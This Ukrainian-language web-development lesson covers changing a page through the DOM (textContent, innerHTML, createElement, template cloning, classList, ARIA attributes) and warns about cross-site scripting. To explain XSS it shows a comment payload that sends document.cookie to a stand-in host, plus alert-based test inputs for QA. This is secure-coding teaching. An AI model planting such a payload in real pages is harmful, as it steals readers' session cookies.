# Зміна сторінки

Знайти елемент — пів справи. Далі скрипт показує дані: виводить список товарів з API, додає коментар, ховає повідомлення, позначає вибраний фільтр. Усе це — зміни DOM, і браузер одразу перемальовує сторінку.

## Текст: textContent

```ts
const counter = document.querySelector('#unread');
if (!counter) throw new Error('Немає #unread');
counter.textContent = '12';
```

`textContent` записує **текст**: усе, що в ньому схоже на теги, показується як є. Саме це потрібно для даних — назв, імен, коментарів.

## innerHTML і XSS

`innerHTML` записує **HTML-розмітку**: браузер розбирає рядок і створює з нього елементи. Новинний сайт виводить коментар:

```ts
comment.innerHTML = `<p>${text}</p>`;   // небезпечно, якщо text прийшов від людини
```

Якщо хтось напише коментар `<img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)">`, браузер створить картинку, вона «не завантажиться» — і виконається чужий код на сторінці кожного читача. Це **XSS** (cross-site scripting), одна з найпоширеніших вразливостей вебу.

Правило: **дані — лише через `textContent`** (або властивості на кшталт `value`, `src`, `alt`). `innerHTML` — тільки для власної статичної розмітки без жодних даних, а надійніше — `createElement` чи `<template>`.

## Створити й вставити елементи

```ts
const item = document.createElement('li');
item.className = 'news-item';
item.textContent = 'Відкрито нову бібліотеку';
list.append(item);        // у кінець списку
```

| Метод | Куди |
|---|---|
| `parent.append(a, b)` | у кінець батька |
| `parent.prepend(a)` | на початок батька |
| `el.before(a)` / `el.after(a)` | перед / після елемента, як сусіда |
| `el.remove()` | прибрати елемент |
| `parent.replaceChildren(a, b)` | замінити весь вміст (без аргументів — очистити) |

## <template>: розмітка без innerHTML

Для повторюваних карток розмітку зручно тримати в HTML:

```html
<template id="news-card">
  <article class="news-card">
    <h2 class="news-title"></h2>
    <p class="news-date"></p>
  </article>
</template>
```

```ts
const template = document.querySelector<HTMLTemplateElement>('#news-card');
if (!template) throw new Error('Немає #news-card');

articles.forEach((article) => {
  const card = template.content.firstElementChild?.cloneNode(true) as HTMLElement;
  const title = card.querySelector('.news-title');
  if (title) title.textContent = article.title;
  feed.append(card);
});
```

Вміст `<template>` браузер не показує — це заготовка. `cloneNode(true)` робить **копію** з усіма нащадками; без копії ти перенесеш саму заготовку, і вона закінчиться після першої картки.

## Класи, атрибути, hidden

```ts
card.classList.add('news-card--fresh');
card.classList.remove('news-card--old');
card.classList.toggle('news-card--saved', isSaved);   // другий аргумент: додати чи прибрати
card.dataset.id = article.id;                        // data-id="…"
link.setAttribute('aria-current', 'page');
banner.hidden = true;                                // те саме, що атрибут hidden
```

Вигляд краще міняти **класами**, а не `el.style.color = …`: стилі лишаються в CSS, а скрипт лише перемикає стан. ARIA-атрибути (`aria-expanded`, `aria-pressed`, `aria-current`) змінює теж скрипт — так екранний читач чує те саме, що бачить людина (модуль HTML, урок 8).

> [!WARNING]
> `element.hidden = true` не допоможе, якщо в CSS для нього є `display: flex` чи `display: grid`: правило автора сильніше за стиль браузера для `[hidden]`. Тоді додай у CSS `[hidden] { display: none !important; }` (тут `!important` виправданий).

> [!QA]
> Перевірка на XSS — у чек-листі кожного поля, яке потім десь показується: ім'я, коментар, назва списку. Введи `<b>test</b>` чи `<img src=x onerror=alert(1)>`: на екрані має з'явитися саме цей текст, а не жирне слово чи виконаний код.

## Підсумок

- Дані — через `textContent`; `innerHTML` з даними відкриває XSS.
- `createElement` + `append` / `prepend` / `before` / `after`, `remove`, `replaceChildren`.
- `<template>` + `content.firstElementChild.cloneNode(true)` — заготовка повторюваних карток.
- `classList.add / remove / toggle`, `dataset`, `setAttribute`, `hidden`, ARIA-атрибути — стан на сторінці.
